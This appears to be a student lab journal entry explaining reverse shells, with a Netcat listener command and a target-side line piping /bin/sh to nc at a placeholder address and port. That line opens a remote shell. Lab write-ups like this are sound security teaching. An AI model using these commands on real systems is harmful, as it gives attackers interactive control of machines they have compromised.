# Reverse Shell
A reverse shell is a shell session established on a connection that is initiated from a remote machine, not from the local host. Attackers who successfully exploit a remote command execution vulnerability can use a reverse shell to obtain an interactive shell session on the target machine and continue their attack.
## Listener
* For this lab, we used Netcat (NC) on our Linux machine as the listener. 
  * `nc -nlv -p 4449`
  * `-n` numeric-only IP addresses, no DNS
  * `-l` listen mode, for inbound connects
  * `-v` verbose [use twice to be more verbose]
  * `-p` port
## Target
* Use the following command to send the request to the listener
  * `/bin/sh | nc <address> <port>`
* For this lab, I used the PHP script that I wrote in the previous lab
  * [FTP Server Exploit](https://github.com/WyattRuttle/TechJournal/wiki/FTP-Server-Exploit)

